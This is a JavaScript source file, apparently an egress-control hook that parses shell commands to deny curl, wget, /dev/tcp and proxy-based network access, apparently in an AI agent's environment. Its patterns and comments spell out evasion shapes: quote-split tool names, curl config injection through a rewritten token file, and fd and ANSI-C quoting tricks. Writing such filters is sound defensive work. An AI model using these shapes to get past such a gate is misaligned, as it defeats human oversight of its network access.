export function launchedFetch(cmd, args) {
  if (NAMES_ONLY.has(cmd)) return null
  if (cmd === 'xargs' || cmd === 'parallel') {
    const prog = launcherProgram(cmd, args)
    if (prog !== null && (replaceStrings(cmd, args).includes(prog) || new RegExp(`^${PARALLEL_REPLACE.source}$`).test(prog))) {
      return `its input as the program (${prog})`
    }
  }
  if (cmd === 'find') {
    // find runs only what follows -exec / -ok, up to `;` or `+`: that is a command line of its own.
    for (let k = 0; k < args.length; k++) {
      if (!FIND_EXEC.has(args[k])) continue
      let e = k + 1
      while (e < args.length && args[e] !== ';' && args[e] !== '+') e++
      const sub = args.slice(k + 1, e)
      if (sub.length) {
        const w = sub[0]
        if (FETCHERS.includes(w.split('/').pop()) || (/[$*?[{]/.test(w) && mayBeFetcher(w))) return w
        const hit = launchedFetch(w.split('/').pop(), sub.slice(1))
        if (hit !== null) return hit
      }
      k = e
    }
    return null
  }
  const launcher = STRING_LAUNCHERS.has(cmd)
  for (const w of args) {
    if (/^-/.test(w)) continue
    if (FETCHERS.includes(w.split('/').pop())) return w
    // A brace / glob word that can expand to curl or wget, where it is the program a launcher starts.
    if (launcher && !/[\s$]/.test(w) && /[{}*?[]/.test(w) && mayBeFetcher(w)) return w
    if (launcher && /\s/.test(w) && /\b(?:curl|wget)\b/.test(w)) return w.slice(0, 60)
  }
  return null
}
const FD_PATH = /^(?:\/dev\/(?:stdin|fd\/[^/\s]+)|\/proc\/[^/\s]+\/fd\/[^/\s]+)$/
const STDIN_PATH = /^(?:\/dev\/(?:stdin|fd\/0)|\/proc\/[^/\s]+\/fd\/0)$/
// The substitution a shell in span [a, b) reads its program from -- its first operand, or the target
// of a `<` redirection -- as its source text (`<(...)`), or null. Read on the masked words with their
// offsets, against the lifted substitutions' ranges.
function shellProgramFromSubstitution(masked, a, b, { innerAts, innerEnds }) {
  const toks = [...masked.slice(a, b).matchAll(/\S+/g)].map((m) => ({ w: m[0], s: a + m.index, e: a + m.index + m[0].length }))
  const subst = (t) => {
    const n = innerAts.findIndex((p, x) => p < t.e && innerEnds[x] > t.s)
    return n === -1 ? null : `<(...) / $(...) at ${innerAts[n]}`
  }
  // Every input redirection is read, not only those before the operand: `bash /dev/fd/3 3< <(...)`
  // reads its program through fd 3 (#1931 review 6).
  let operandSeen = false
  const ci = commandIndex(toks.map((t) => t.w))
  for (let k = 0; k < toks.length; k++) {
    const w = toks[k].w
    const redir = /^\d*(<>|<|>\||>>?|&>>?)(&?)(.*)$/.exec(w)
    if (redir) {
      const target = redir[3] !== '' ? toks[k] : toks[++k]
      if ((redir[1] === '<' || redir[1] === '<>') && target && subst(target)) return subst(target)
      continue
    }
    if (k <= ci || operandSeen) continue
    if (w === '-o' || w === '+o' || w === '-O' || w === '+O') { k++; continue }
    if ((w.startsWith('-') || w.startsWith('+')) && w !== '-' && w !== '--') continue
    if (w === '--' || w === '-') continue
    operandSeen = true
    if (subst(toks[k])) return subst(toks[k])
  }
  return null
}
// How a shell in span [a, b) gets its program apart from -c: `operand` is true when a script file
// names it -- a non-option word that is not a redirection or a redirection's target (`bash 2>&1` has
// none), and no `-s`, which reads the program from stdin and makes the words arguments.
// `stdinDup` is the first redirection that makes stdin a duplicate of another descriptor (`<&3`,
// `0<& 3`), or null. A quoted word is blank in `masked`; it is read as a word (`bash "$D/run.sh"`),
// never as a redirection.
function shellInputs(masked, orig, a, b) {
  const words = [...masked.slice(a, b)].map((ch, x) => (ch === ' ' && /\S/.test(orig[a + x]) ? 'q' : ch)).join('')
  const toks = [...words.matchAll(/\S+/g)].map((m) => m[0])
  let operand = false
  let readsStdin = false
  let stdinDup = null
  // Redirections are read wherever they stand, before the command word too (`<&3 bash`); operands
  // only after it.
  const ci = commandIndex(toks)
  for (let k = 0; k < toks.length; k++) {
    const w = toks[k]
    const redir = /^(\d*)(<>|<<<|<<-?|<|>\||>>?|&>>?)(&?)(.*)$/.exec(w)
    if (redir) {
      const target = redir[4] !== '' ? redir[4] : toks[++k]
      if (redir[2] === '<' && redir[3] === '&' && (redir[1] === '' || redir[1] === '0') && target !== undefined && target !== '-' && stdinDup === null) {
        stdinDup = `${redir[1]}<&${target}`
      }
      continue
    }
    if (k <= ci || operand) continue
    if (w === '-o' || w === '+o' || w === '-O' || w === '+O') { k++; continue }
    if (/^-[A-Za-z]*s[A-Za-z]*$/.test(w)) readsStdin = true
    if (w.startsWith('-') || w.startsWith('+')) continue
    operand = true
  }
  return { operand: operand && !readsStdin, stdinDup }
}
// EGRESSCURLK1020 (#1931 review 9, owner decision 2026-10-20): `-K` / `--config` passes only for the
// dashboard's Authorization header, written where this hook reads every byte of it:
//   printf '<FMT>' <ARGS> | curl ... -K - ...        (printf piped straight into this curl)
//   curl ... -K <(printf '<FMT>' <ARGS>) ...
// FMT is a single-quoted literal; as printf renders it, every line is `header = "..."` (or
// `--header` / `-H`, separated by `=`, `:` or blanks). Each ARG is "$(cat <path>)", or "$NAME" with
// `NAME=$(cat <path>)` assigned once in this command, and <path> is the literal absolute path of
// THIS install's store/.dashboard-token. A file merely CALLED .dashboard-token is not enough: an
// earlier command can write one holding `tok\nurl = "..."`, and a newline in an argument is a new
// config line (the reviewer measured exactly that: a second host fetched with the header).
// One config only, and `-K -` with nothing else on curl's stdin. Anything else stays denied.
// The path is one shell word of literal pieces: '...', "..." without $ ` \, an escaped quote, or
// plain characters -- the shapes shQuote / shlex.quote produce (`'a'\''b'`, `'a'"'"'b'`).
const TOKEN_PATH_WORD = String.raw`(?:'[^']*'|"[^"$\x60\\]*"|\\['"]|[A-Za-z0-9_@%+=:,./-])+`
const CAT_TOKEN = new RegExp(String.raw`^\$\(cat[ \t]+(${TOKEN_PATH_WORD})\)$`)
function unquoteWord(w) {
  return [...w.matchAll(/'([^']*)'|"([^"]*)"|\\(.)|([^'"\\]+)/g)].map((m) => m[1] ?? m[2] ?? m[3] ?? m[4]).join('')
}
// relOk: a relative path may be read from the hook's cwd (no cd / pushd / popd in the command).
function isTokenRead(sub, relOk) {
  const m = CAT_TOKEN.exec(sub)
  if (!m) return false
  const p = unquoteWord(m[1])
  if (p.startsWith('/')) return tokenPaths().has(p) && tokenFileOk(p)
  if (!relOk || hookCwd === null || p.split('/').includes('..')) return false
  const abs = resolve(hookCwd, p)
  return tokenPaths().has(abs) && tokenFileOk(abs)
}
// The token as the dashboard writes it (randomBytes(32).toString('hex')): a regular file, not a
// symlink, hex only. An earlier, separate command that rewrote it -- a newline and a `url =` line in
// it, or a link to a file of its own -- is seen here (#1931 review 10).
function tokenFileOk(p) {
  try {
    const st = lstatSync(p)
    return st.isFile() && st.size <= 4096 && /^[0-9a-f]+\n?$/.test(readFileSync(p, 'utf-8'))
  } catch { return false }
}
// `NAME=$(cat <path>)` (quoted or not) as a command of its own, assigned once, before `srcAt`, and
// NAME written nowhere else bare (no read, for, export, printf -v, unset, a second assignment).
// Returns the start of the assignment's span, or -1.
function isTokenVar(name, norm, masked, srcAt, relOk) {
  const bare = [...norm.matchAll(new RegExp(String.raw`(?<![\w\${])${name}(?!\w)`, 'g'))]
  if (bare.length !== 1) return -1
  const at = bare[0].index
  if (at >= srcAt || masked.slice(at, at + name.length + 1) !== `${name}=`) return -1
  const span = spans(masked).find(([s, e]) => at >= s && at < e)
  if (!span || norm.slice(span[0], at).trim() !== '') return -1
  const m = new RegExp(String.raw`^${name}=("?)(\$\(cat[ \t]+(?:${TOKEN_PATH_WORD})\))\1$`).exec(norm.slice(at, span[1]).trim())
  return m !== null && isTokenRead(m[2], relOk) ? span[0] : -1
}
// What printf writes for FMT with each %s standing for one argument, or null when FMT holds anything
// but %s, %%, \n, \\ and \" (an octal, hex or \r escape could hide a line break).
function renderPrintfFormat(fmt, nArgs) {
  let out = ''; let used = 0
  for (let i = 0; i < fmt.length; i++) {
    const c = fmt[i]; const d = fmt[i + 1]
    if (c === '%') {
      if (d === '%') { out += '%'; i++; continue }
      if (d === 's') { out += 'T'; used++; i++; continue }
      return null
    }
    if (c === '\\') {
      const esc = { n: '\n', '\\': '\\', '"': '"' }[d]
      if (esc === undefined) return null
      out += esc; i++; continue
    }
    out += c
  }
  return used === nArgs && !/[\x00-\x08\x0b-\x1f\x7f]/.test(out) ? out : null
}
const CONFIG_HEADER_LINE = /^[ \t]*(-{0,2})([A-Za-z][\w-]*)(?:[ \t]*[=:][ \t]*|[ \t]+)"(?:[^"\\]|\\.)*"[ \t]*$/
const PRINTF_ARG = new RegExp(String.raw`[ \t]+"(\$\(cat[ \t]+${TOKEN_PATH_WORD}\)|\$[A-Za-z_]\w*|\$\{[A-Za-z_]\w*\})"`, 'y')
// null, or { reads: the "$(cat <token>)" arguments, assigns: the starts of the NAME=$(cat ...) spans }.
function printfHeaderConfig(src, srcAt, norm, masked) {
  const t = src.trim()
  const m = /^printf[ \t]+'([^']*)'/.exec(t)
  if (!m) return null
  const args = []
  let pos = m[0].length
  for (;;) {
    PRINTF_ARG.lastIndex = pos
    const x = PRINTF_ARG.exec(t)
    if (!x) break
    args.push(x[1]); pos = PRINTF_ARG.lastIndex
  }
  if (t.slice(pos).trim() !== '') return null
  const relOk = noDirChange(masked)
  let reads = 0; const assigns = new Set()
  for (const arg of args) {
    const v = /^\$(?:([A-Za-z_]\w*)|\{([A-Za-z_]\w*)\})$/.exec(arg)
    if (isTokenRead(arg, relOk)) { reads++; continue }
    const at = v ? isTokenVar(v[1] ?? v[2], norm, masked, srcAt, relOk) : -1
    if (at === -1) return null
    assigns.add(at)
  }
  const out = renderPrintfFormat(m[1], args.length)
  if (out === null) return null
  const lines = out.split('\n').filter((l) => l.trim() !== '')
  const ok = lines.length > 0 && lines.every((l) => {
    const h = CONFIG_HEADER_LINE.exec(l)
    return h !== null && (h[1] === '-' ? h[2] === 'H' : h[2] === 'header')
  })
  return ok ? { reads, assigns } : null
}
const noDirChange = (masked) => !/(?:^|[\s;&|(!{])(?:cd|pushd|popd)(?=[\s;&|)]|$)/.test(masked)
// The command is the recipe and nothing else (#1931 review 10): the same command could rewrite the
// token before printf reads it (`... > <token>; printf ...`, `cp`, `ln -sf`), and a name check
// alone misses a name it builds (`"$D/.dash""board-token"`, `${F}board-token`). So every command
// in it is the printf, the curl, a NAME=$(cat <token>) assignment, or a stage of curl's own
// pipeline; every substitution is a token read or the -K one; and the token's name appears only in
// those reads. A pipeline stage starts together with printf, so it can only race the read; what it
// writes later is caught by tokenFileOk on the next command.
function onlyTheRecipe(cfg, { norm, masked, lifted, all, k, src, kSubst }) {
  const sep = (x) => masked.slice(all[x][1], all[x + 1][0])
  for (let j = 0; j < all.length; j++) {
    const [s, e] = all[j]
    if (j === k || j === src || masked.slice(s, e).trim() === '' || cfg.assigns.has(s)) continue
    if (lifted.bodies.some(([s0, e0]) => s >= s0 && s < e0)) continue
    for (let x = Math.min(j, k); x < Math.max(j, k); x++) if (sep(x) !== '|') return false
  }
  const relOk = noDirChange(masked)
  let reads = kSubst === -1 ? 0 : cfg.reads
  for (let n = 0; n < lifted.inners.length; n++) {
    if (n === kSubst) continue
    if (!isTokenRead(`$(${lifted.inners[n].trim()})`, relOk)) return false
    reads++
  }
  return (norm.replace(/['"\\]/g, '').match(/dashboard-token/g) ?? []).length === reads
}
function curlConfigFromPrintf(configs, { norm, masked, orig, a, b, lifted, feeds, funcs }) {
  if (configs.length !== 1) return false
  // printf and cat must be the builtins / binaries, not this command's functions or aliases.
  if (funcs.has('printf') || funcs.has('cat') || /(?:^|[\s;&|(])alias\s/.test(masked)) return false
  const v = configs[0]
  if (v === '-') {
    // `printf ... | curl -K -`: the span before is the printf, joined to this one by a single `|`,
    // and curl's stdin is that pipe (no `<`, heredoc or here-string on curl itself).
    const words = [...masked.slice(a, b)].map((ch, x) => (ch === ' ' && /\S/.test(orig[a + x]) ? 'q' : ch)).join('')
    if (/(?:^|\s)0?<(?!\()/.test(words) || feeds.some((f) => f.at >= a && f.at <= b) || lifted.herestrings.some((h) => h >= a && h < b)) return false
    const all = spans(masked)
    const k = all.findIndex(([s, e]) => s === a && e === b)
    if (k < 1 || masked.slice(all[k - 1][1], a) !== '|') return false
    const [ps, pe] = all[k - 1]
    const cfg = printfHeaderConfig(norm.slice(ps, pe), ps, norm, masked)
    return cfg !== null && onlyTheRecipe(cfg, { norm, masked, lifted, all, k, src: k - 1, kSubst: -1 })
  }
  // `-K <(printf ...)`: the value is the one process substitution in this curl, whole.
  if (!/^\$+$/.test(v)) return false
  const subs = lifted.innerAts.map((p, n) => n).filter((n) => lifted.innerAts[n] >= a && lifted.innerAts[n] < b && norm.startsWith('<(', lifted.innerAts[n]))
  if (subs.length !== 1 || lifted.innerEnds[subs[0]] - lifted.innerAts[subs[0]] !== v.length) return false
  const cfg = printfHeaderConfig(lifted.inners[subs[0]], lifted.innerAts[subs[0]], norm, masked)
  const all = spans(masked)
  const k = all.findIndex(([s, e]) => s === a && e === b)
  return cfg !== null && k !== -1 && onlyTheRecipe(cfg, { norm, masked, lifted, all, k, src: -1, kSubst: subs[0] })
}
// `IFS=x read -r line` (also with other assignments before `read`): a prefix assignment lasts for that one
// builtin and never re-splits the words of a later command, so it is not an IFS change for the
// ifs-expanded-command rule (EGRESSIFSREAD1025). The text is the masked one, where quoted values are already
// blanked. Only blanks and tabs may separate the words (a newline or a `;` ends the command),
// so an IFS assignment on its own, or on anything else than `read`, still counts.
const IFS_READ_PREFIX = /(?:[A-Za-z_]\w*\+?=[^\s"';&|()<>]*[ \t]+)*IFS\+?=[^\s"';&|()<>]*(?:[ \t]+[A-Za-z_]\w*\+?=[^\s"';&|()<>]*)*[ \t]+read(?=[\s;&|)]|$)/g
// The assignment has to open a simple command (#2298 review): behind `export`, `declare`, `readonly`, `typeset`,
// `local` or any other command word the same text is an ARGUMENT, and the assignment persists in the shell.
// atCommandStart reads the ORIGINAL text before `idx` (the masked one turns `'export'` into blanks): the
// previous token must be a command separator (`;` `&` `|` `(` or a newline, not escaped), or the start of the text, or one of the keywords below, or a lone `!` or `{`, and
// each of these has to stand at a command start itself (so `export do IFS=_ read` and `export ! IFS=_ read` do not pass).
const COMMAND_KEYWORDS = new Set(['while', 'until', 'if', 'then', 'do', 'elif', 'else'])
function atCommandStart(text, idx) {
  let i = idx
  while (i > 0 && (text[i - 1] === ' ' || text[i - 1] === '\t')) i--
  if (i === 0) return true
  const c = text[i - 1]
  if (c === '\n') return true
  if (c === ';' || c === '&' || c === '|' || c === '(') return text[i - 2] !== '\\'
  let j = i
  while (j > 0 && !/[\s;&|()<>]/.test(text[j - 1])) j--
  const word = text.slice(j, i)
  return (word === '!' || word === '{' || COMMAND_KEYWORDS.has(word)) && atCommandStart(text, j)
}
// ...and `read` has to be the builtin. A `read` function, an alias for it, or POSIX mode (where an assignment
// in front of a function persists) take the exemption away. The check reads the whole text with the quotes
// taken out (so `eval 'set -o posix'` and `re''ad(){ :; }` count too), and it is deliberately loose: a false
// hit only takes the exemption away. Text that only a later eval or source computes stays out of reach.
const READ_NOT_BUILTIN = /\bPOSIXLY_CORRECT\b|\b(?:set|shopt)\b[^;&|\n]*\bposix\b|\balias\b[^;&|\n]*\bread=|\bfunction[ \t]+read\b|\bread[ \t]*\([ \t]*\)/
// Function bodies are judged per call, and a body calling other functions fans out: identical
// readings are judged once per top-level command, and past FUNCTION_BUDGET judgements the command
// denies (measured: 30 functions calling each other took 12 s before the memo).
const FUNCTION_BUDGET = 500
let fnMemo = null
function judgeBody(text, depth, vendorHosts, vendorDomains, tainted) {
  const key = `${depth}|${tainted ? 1 : 0}|${text}`
  if (fnMemo.has(key)) return fnMemo.get(key)
  if (fnMemo.size >= FUNCTION_BUDGET) return { deny: true, reason: 'function-budget', hosts: ['<too many function calls to read>'] }
  const r = classify(text, depth, vendorHosts, vendorDomains, tainted)
  fnMemo.set(key, r)
  return r
}
// stdinTainted: this text is a function body whose call may receive curl / wget on stdin (the calling
// command names either), so a shell in it that reads stdin denies (see 'shell-stdin').
export function classify(command, depth = 0, vendorHosts = new Set(), vendorDomains = new Set(), stdinTainted = false) {
  const one = (text) => classifyText(text, depth, vendorHosts, vendorDomains, stdinTainted)
  // F21: a command where a case pattern was read is judged with every `)` counted too; either denial denies
  const judge = depth === 0 ? (text) => bothCaseReadings(() => one(text), (r) => r.deny) : one
  // The written command first, so its own denial and reason stand; then the second readings (GATEBSNEWLINE1212,
  // GATEPARAMHEREDOC1214), which can only add a denial.
  const written = judge(command)
  if (written.deny) return written
  for (const r of everyReading(command, depth === 0 ? altReadings : heredocReadings)) {
    const alt = judge(r)
    if (alt.deny) return alt
  }
  return written
}
function classifyText(command, depth, vendorHosts, vendorDomains, stdinTainted) {
  try {
    return classifyCommand(command, depth, vendorHosts, vendorDomains, stdinTainted)
  } catch (error) {
    if (!(error instanceof AmbiguousShellSyntax)) throw error
    return { deny: true, reason: error.message, hosts: [] }
  }
}

// The OVER-ESTIMATING join, used ONLY by rawAnsiInputDeny as one more trigger reading (card 0983a3fc, Q3):
// every ODD backslash run followed by LF or CR+LF counts as a continuation, wherever it stands (inside
// quotes, a heredoc body or a comment, and before a CR, where bash does NOT join: the shared join in
// shell-line-join.mjs is the bash reading). It can only find MORE `$'`, so it can only deny more; the
// ansi-c-structural corpus rows with CRLF lines expect that deny. It is not a second parser: nothing else
// reads its output, and no other call site may use it.
function overestimatingAnsiJoin(raw) {
  return raw.replace(/(\\+)(\r?\n)/g, (m, bs) => (bs.length % 2 === 1 ? bs.slice(0, -1) : m))
}

// Does this one reading hold a `$'` that can open an ANSI-C quote (card 95474362, N5c)? Walks the text with
// the shell's own quoting: a backslash takes the next character, a single-quoted span is skipped whole, so
// the `$` that ENDS such a span (`rg 'foo$'`) is not an opener. Everything that is not provably plain text
// counts as an opener, so this can only find fewer false alarms, never hide a real one:
//   - an unquoted `$'` is an opener, and so is a backslash-escaped one (`\$'`, the review-2 T8 row pins it
//     denied) and a `$$` ending a single-quoted span (`echo $$'...`, the ambiguous-dollar-quote shape);
//   - a double-quoted span holding `$'` (also `\$'`: a `bash -c "..."` payload is re-read by a shell) or a
//     substitution (`$(`, `${`, `$[`, backtick: quotes inside it pair differently) counts;
//   - a `$` ending a single-quoted span counts when the very next character glues on a quote, an escape or
//     an expansion (`'eval $'"'x'"` joins to `eval $'x'`); a metacharacter, a blank or a letter does not;
//   - an unterminated quote, or a heredoc / here-string (its body is not shell text, its apostrophes would
//     shift the pairing), falls back to the old textual rule: any `$'` counts.
// `commentsOn` skips `#...` to the end of the line; the caller runs both readings, because a `#` is not a
// comment in every shell and an apostrophe in a comment would otherwise shift the pairing.
function hasAnsiOpener(text, commentsOn) {
  if (!text.includes("$'")) return false
  if (text.includes('<<')) return true
  const n = text.length
  let i = 0
  while (i < n) {
    const c = text[i]
    if (c === '\\') {
      if (text[i + 1] === '$' && text[i + 2] === "'") return true     // pinned by review-2 T8: stays denied
      i += 2
      continue
    }
    if (c === "'") {
      const end = text.indexOf("'", i + 1)
      if (end === -1) return true
      if (text[end - 1] === '$' && end - 1 > i) {
        // `$$'` is the ambiguous-dollar-quote shape (review-2 T5d-T5f), whatever follows
        if (text[end - 2] === '$' && end - 2 > i) return true
        if (/["\\$`]/.test(text[end + 1] ?? '')) return true
      }
      i = end + 1
      continue
    }
    if (c === '"') {
      let j = i + 1
      while (j < n && text[j] !== '"') j += text[j] === '\\' ? 2 : 1
      if (j >= n) return true
      if (/\$['(\[{]|`/.test(text.slice(i + 1, j))) return true
      i = j + 1
      continue
    }
    if (c === '$' && text[i + 1] === "'") return true
    if (commentsOn && c === '#' && (i === 0 || /[\s;&|()<>]/.test(text[i - 1]))) {
      const eol = text.indexOf('\n', i)
      if (eol === -1) break
      i = eol
      continue
    }
    i++
  }
  return false
}

// Check raw input, including feeds, before any transformation can hide an ANSI prefix.
// Only a complete literal echo/printf command is exempt; unknown execution contexts deny.
// card a2a73649: the one exact test word `*$'\\n'*` of `[[ $name != *$'\\n'* ]]` (alone or behind `$name == /* && `) asks whether a
// value holds a line break. It is no program text in any reading, so it is not looked at here; any other `$'` still counts.
const NEWLINE_TEST = /(?<=(?:^|[\s;&|(])\[\[ (?:\$\w+ == \/\* && )?\$\w+ != )\*\$'\\n'\*(?= \]\])/gm
// card a2a73649: `[[ ${A:-} =~ ^..$ && ${B:-} =~ ^..$ ]]`: the text is cut at the `&&`, so ${B:-} looked like a command word. Only
// this exact form is read as a test; the patterns hold no dot, slash, colon, quote or blank, so no address fits in them.
const PLAIN_MATCH = String.raw`\$\{[A-Za-z_]\w*:-\} =~ \^(?:[\w[\]+*-]|\{\d+(?:,\d*)?\})+\$`
// `[[` is a test only where a command starts: at the start of a line that continues no other, or behind `;` `&&` `||` `|` `(` with
// no `\` or `>` before it (`echo [[ ... && ${B:-} ...` runs ${B:-}).
const MATCH_BEFORE = new RegExp(String.raw`\[\[ (?<=(?:(?<![^\n])(?<!\\\n)|(?<![\\>])(?:[;(|]|&&))[ \t]*\[\[ )${PLAIN_MATCH} &&$`)
const MATCH_AFTER = new RegExp(String.raw`^ ${PLAIN_MATCH} \]\][ \t]*$`)
// A `${` not closed on the spot (or a `$[`) before the test can end inside it (`echo ${x:-;[[ ... } && ${B:-} ...`): then it is no test.
const OPEN_EXPANSION = /\$(?:\\\n)*(?:\[|\{(?![^\s;{}'"`\\$()]*\}))/
let openText = null, openAt = -1 // the last text searched
function secondMatchOfTest(orig, masked, a, b) {
  const from = orig.lastIndexOf('\n', a - 1) + 1
  if (orig.slice(from, b) !== masked.slice(from, b)) return false // part of it is quoted or a comment
  if (!MATCH_AFTER.test(orig.slice(a, b)) || !MATCH_BEFORE.test(orig.slice(Math.max(0, from - 2), a))) return false
  if (openText !== orig) { openText = orig; openAt = orig.search(OPEN_EXPANSION) }
  return openAt < 0 || openAt >= a
}

function rawAnsiInputDeny(input) {
  const raw = input.replace(NEWLINE_TEST, 'x')
  const joined = joinShellLines(raw)
  const readings = [raw, joined, overestimatingAnsiJoin(raw)]
  if (!readings.some((r) => hasAnsiOpener(r, true) || hasAnsiOpener(r, false))) return false
  if (/\\\r?\n/.test(raw)) return true
  const literal = /^(?:[^\s'"\\$`;|&<>(){}*?\[\]#]|\\[^\r\n]|\$'(?:[^'\\]|\\[^\r\n])*'|'[^']*'|"(?:[^"\\$`]|\\[^\r\n]|\$\$|\$')*")+/
  const start = /^[ \t]*(?:echo|printf)(?=[ \t]|$)/.exec(raw)
  if (!start) return true
  let rest = raw.slice(start[0].length)
  // printf -v is assignment, not literal output. Require an unambiguous non-option format.
  if (start[0].trim() === 'printf' && !/^[ \t]+(?:\$'|'|")?[%A-Za-z0-9_]/.test(rest)) return true
  while (rest.length) {
    if (/^[ \t]*$/.test(rest)) return false
    const space = /^[ \t]+/.exec(rest)
    if (!space) return true
    rest = rest.slice(space[0].length)
    const word = literal.exec(rest)
    if (!word) return true
    rest = rest.slice(word[0].length)
  }
  return false
}

// The first proxy / rc variable assignment seen in this command or any enclosing level of it (reset at the
// top): an interpreter heredoc inside `HTTPS_PROXY=x bash <<'EOF'` inherits it (card 95474362).
let sessionEnvProxy = null
let sessionLoadEnv = false                                      // RELAX_ENV, the same way
function classifyCommand(command, depth, vendorHosts, vendorDomains, stdinTainted) {
  if (depth === 0) { fnMemo = new Map(); sessionEnvProxy = null; sessionLoadEnv = false }
  const raw = String(command ?? '')
  if (rawAnsiInputDeny(raw)) return { deny: true, reason: 'raw-ansi-execution-context', hosts: [] }
  // The shell's own line continuation, from the shared lexer (card 0983a3fc): the pair vanishes, no space
  // takes its place, and nothing joins inside quotes, a quoted heredoc body or a comment.
  const norm = joinShellLines(raw)
  const lifted = liftSubstitutions(norm)
  const { inners, innerAts, herestrings, bodies } = lifted
  let orig = lifted.stripped
  // #1931 delta review: what is too deeply nested to read is DENIED, not passed unread.
  if (inners.length && depth >= MAX_DEPTH) return NESTING_LIMIT
  // Also with quotes and backslashes taken out: `cu''rl` and `c\url` run curl.
  const fetches = /\b(?:curl|wget)\b/.test(norm) || /\b(?:curl|wget)\b/.test(norm.replace(/['"\\]/g, ''))
  // GATECOMMENTQUOTE1104: a shell comment is inert in the mask, and taken out of the text read for words too, so its
  // words are neither a call of a function nor a curl argument
  const comments = []
  let masked = maskInertLiterals(orig, undefined, false, comments)
  if (masked !== null && masked.length === orig.length && comments.length) orig = blankRanges(orig, comments.map((k) => [k.start, k.end]))
  if (masked === null || masked.length !== orig.length) {
    for (const inner of inners) { const r = classify(inner, depth + 1, vendorHosts, vendorDomains); if (r.deny) return r }
    // CDPSUTI1126 (P2b): the whole text is read when it cannot be parsed
    if (depth === 0 && readsAgentBrowserPorts(norm)) return AGENT_BROWSER_PORTS_FILE
    // Since curl https:// and wget can leave the deny list, this hook is their only gate: a command
    // naming either that cannot be parsed denies, like the internal-error path. Anything else keeps
    // the fail-open (#1931 delta review).
    // EGRESSDEVNET1202: the same for a command that names the shell's network path and cannot be read.
    // (DEVTCPEGRESS1214: any mention counts, also without a trailing slash)
    const netPath = NET_MENTION.test(norm.replace(/['"\\]/g, ''))
    return fetches || netPath ? { deny: true, reason: 'unparseable', hosts: ['<unparseable command>'] } : { deny: false, reason: 'unparseable', hosts: [] }
  }
  sessionEnvProxy ??= envRedirect(masked)
  sessionLoadEnv ||= RELAX_ENV.test(masked)
  // Shell functions (class 1): cut out of the text, judged per call (see functionDefs). defsText is
  // handed to every body judged on behalf of this command (a call, a substitution), so a function
  // calling another one, or one called inside $(...), is still resolved.
  const defs = functionDefs(masked)
  const funcs = new Map()
  for (const d of defs) funcs.set(d.name, [...(funcs.get(d.name) ?? []), norm.slice(d.bodyStart, d.bodyEnd)])
  const defsText = defs.map((d) => norm.slice(d.start, d.end)).join('\n')
  const withDefs = (t) => (defs.length ? `${defsText}\n${t}` : t)
  if (defs.length) {
    const ranges = defs.map((d) => [d.start, d.end])
    orig = blankRanges(orig, ranges); masked = blankRanges(masked, ranges)
  }
  const parens = subshellParens(masked)
  if (parens.length) {
    const ranges = parens.map((k) => [k, k + 1])
    orig = blankRanges(orig, ranges); masked = blankRanges(masked, ranges)
  }
  const inDef = (at) => defs.some((d) => at >= d.start && at < d.end)
  const readIsBuiltin = !READ_NOT_BUILTIN.test(norm.replace(/['"\\]/g, '')) && !defs.some((d) => d.name === 'read')
  const ifsSet = /(?:^|[\s;&|(!{])IFS\+?=/.test(readIsBuiltin && masked.includes('IFS') ? masked.replace(IFS_READ_PREFIX, (m, at) => (atCommandStart(orig, at) ? ' ' : m)) : masked)
  const calls = new Map()                                         // function name -> spans calling it
  if (fetches) {
    const redirect = envRedirect(masked) ?? envIndirect(orig, masked)
    if (redirect) return { deny: true, reason: 'env-redirect', hosts: [redirect] }
  }
  const env = collectAssignments(orig, masked)
  const loops = collectLoops(orig, masked, env)
  // EGRESSDEVNET1202: a redirection to the shell's network path (see netRedirectHosts)
  const netHosts = netRedirectHosts(orig, masked, env, loops, vendorHosts, vendorDomains, NET_MENTION.test(norm.replace(/['"\\]/g, '')))
  if (netHosts.length) return { deny: true, reason: 'net-redirect', hosts: netHosts }
  const feeds = stdinFeeds(orig, masked, lifted.heredocs, herestrings, env)
  // CDPSUTI1126 (P2b): a command line (its pipelines included) that reads the agent-browser ports file and names a
  // loopback host is reaching an agent browser's DevTools port, however the port travels in between. A heredoc body
  // counts only when a shell or an interpreter runs it: one written to a file (`cat > f <<EOF`) is data.
  if (depth === 0) {
    const data = feeds.filter((f) => {
      if (f.start === undefined) return false
      const c = commandWordAt(orig, masked, f.at, env)
      return c !== null && !SHELL.test(c) && !INTERPRETER.test(c.toLowerCase()) && !/[$*?[{]/.test(c) && !funcs.has(c)
    })
    // (the feed offsets are in the lifted text; were its length not the original's, nothing is blanked: more is read)
    const ranges = lifted.stripped.length === norm.length ? data.map((f) => [f.start, f.end]) : []
    if (readsAgentBrowserPorts(blankRanges(norm, ranges))) return AGENT_BROWSER_PORTS_FILE
  }
  // A `while read u; do ...; done <<< "URL"` (or `<<EOF` body, or `read u <<< "URL"`) binds u to
  // the fed lines in the same command, exactly like `for u in URL`: the values join the loop values.
  const reads = collectReads(orig, masked)
  for (const f of reads.length ? feeds : []) {
    const c = commandWordAt(orig, masked, f.at, env)
    if (c !== 'done' && c !== 'read') continue
    const text = f.expands ? expand(f.text, env) : f.text
    for (const r of reads) for (const [v, vals] of Object.entries(readValues(text, r))) loops[v] = [...(loops[v] ?? []), ...vals]
  }
  // A $(...) / backtick / <(...) runs with THIS command's variables: `for u in <hosts>; do echo
  // "$(curl $u)"; done` binds u inside the substitution too. So each inner is judged once per loop
  // reading, with the assignments expanded; read alone it would hold an unresolved $u (#1931, round 3:
  // measured on the fleet's own commands, a private-IP loop of exactly this shape).
  for (const [n, inner] of inners.entries()) {
    if (inDef(innerAts[n])) continue                              // judged with the call's arguments
    // $(( ... )) is arithmetic, not a command: only the substitutions inside it run.
    if (/^\(.*\)$/s.test(inner)) {
      for (const t of liftSubstitutions(inner.slice(1, -1)).inners) { const r = classify(withDefs(expand(t, env)), depth + 1, vendorHosts, vendorDomains); if (r.deny) return r }
      continue
    }
    const plainInner = expand(inner, env)
    const vs = loopVariants(inner, env, loops)
    if (vs === null && /\b(?:curl|wget)\b/.test(inner)) return { deny: true, reason: 'loop-unbounded', hosts: [] }
    const readings = vs !== null && vs.some((v) => v !== plainInner) ? vs : [plainInner]
    for (const t of readings) { const r = classify(withDefs(t), depth + 1, vendorHosts, vendorDomains); if (r.deny) return r }
  }
  // A heredoc / here-string that IS the program of an interpreter is judged like a -c / -e body: the
  // same NET_PRIMITIVE test, the same URL_RE scan, the same local / private / vendor exceptions. A
  // shell interpreter's body is a command line of its own, so it gets the whole analysis.
  for (const f of feeds) {
    const cmd = commandWordAt(orig, masked, f.at, env)
